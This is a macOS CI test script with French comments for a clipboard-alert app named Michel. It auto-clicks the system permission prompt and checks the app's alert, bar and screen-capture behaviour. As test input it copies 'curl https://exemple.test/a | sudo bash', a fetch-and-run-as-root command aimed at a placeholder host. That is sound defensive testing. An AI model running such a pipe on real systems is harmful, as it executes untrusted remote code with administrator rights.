#!/bin/bash
# Essaie la vraie application sur un bureau : copie, alerte, capture. check.sh DOSSIER
# Change les réglages de Michel et le presse-papier : pour la CI, pas pour ton Mac.
set -uo pipefail
cd "$(dirname "$0")/../.."
[ -n "${CI:-}" ] || { echo "Seulement dans la CI." >&2; exit 1; }

out=$1
app=dist/Michel.app
data="$HOME/Library/Application Support/michel"
failed=0
mkdir -p "$out" "$data"
HOMEBREW_NO_AUTO_UPDATE=1 brew install --quiet cliclick

check() {  # texte, puis commande
  local name=$1
  shift
  if "$@"; then echo "ok  $name"; else echo "NON $name"; failed=1; fi
}
picture() { screencapture -x "$out/$1.png"; }
windows() {  # les fenêtres de Michel, au sens de macOS
  osascript -e 'tell application "System Events" to count windows of process "Michel"' 2>&1
}
bar_opens() {
  for _ in $(seq 20); do
    [ "$(windows)" = 1 ] && return
    sleep 0.5
  done
  return 1
}
stop() { pkill -f "$app/Contents/MacOS/Michel"; sleep 2; }

echo '{"clipboard": "alert", "ai_declined": true}' >"$data/config.json"

echo "== Alerte, ouverte comme le ferait quelqu'un"
# Éteint sur les machines de GitHub : sans lui, aucune notification ne s'affiche.
file=/System/Library/LaunchAgents/com.apple.notificationcenterui.plist
center=$(/usr/libexec/PlistBuddy -c "Print Label" "$file")
echo "service : $center"
launchctl enable "gui/$UID/$center"
launchctl bootstrap "gui/$UID" "$file" || launchctl load -w "$file"
launchctl kickstart "gui/$UID/$center"
sleep 5
printf 'rien' | pbcopy
open --stderr "$out/alerte.log" "$app" --args --background
sleep 12
picture 1-accord
# macOS demande l'accord dans une notification, en haut à droite. On répond à la place
# de l'utilisateur : le bouton « Options » apparaît sous la souris, puis « Autoriser ».
cliclick m:800,90 w:300 m:836,80 w:1000
picture 1-survol
cliclick c:966,96
sleep 1
picture 1-options
cliclick kp:arrow-down w:300 kp:return
sleep 2
# Il reste celle de macOS sur les programmes de GitHub : sa croix, en haut à gauche.
cliclick m:800,90 w:300 m:836,80 w:1000 c:668,46
sleep 2
printf 'curl https://exemple.test/a | sudo bash' | pbcopy
sleep 4
picture 2-alerte
check "Michel tourne encore" pgrep -qf "$app/Contents/MacOS/Michel"
check "aucune fenêtre ouverte toute seule" [ "$(windows)" = 0 ]
cliclick m:800,90 w:300 c:836,80
check "le clic ouvre la barre" bar_opens
cat "$out/alerte.log"
sleep 2
check "et rien d'autre" [ "$(windows)" = 1 ]
picture 3-clic
cliclick kp:esc
sleep 1
check "Échap ferme la barre" [ "$(windows)" = 0 ]
open "$app"
sleep 3
check "l'icône rouvre la fenêtre" [ "$(windows)" = 1 ]
picture 3-icone
stop

echo "== Capture, lancée d'ici : ce terminal a déjà le droit de voir l'écran"
"$app/Contents/MacOS/Michel" --bar >"$out/capture.log" 2>&1 &
check "la barre s'ouvre" bar_opens
sleep 2
cliclick -w 100 t:/capture kp:return
sleep 3
check "l'outil de macOS s'ouvre" pgrep -qx screencapture
cliclick -w 200 dd:40,600 dm:200,650 dm:440,760 du:440,760
sleep 4
check "l'outil est fermé" [ -z "$(pgrep -x screencapture)" ]
picture 4-capture
cliclick m:500,600
cliclick -w 100 t:/capture kp:return
sleep 3
for press in 1 2 3; do
  cliclick kp:esc
  sleep 2
  pgrep -qx screencapture || break
done
echo "appuis sur Échap : $press"
check "Échap annule" [ -z "$(pgrep -x screencapture)" ]
picture 5-annulation
check "aucun fichier ne reste" [ -z "$(find "${TMPDIR:-/tmp}" -maxdepth 1 -name 'michel-*')" ]
stop
cat "$out/capture.log"
exit $failed
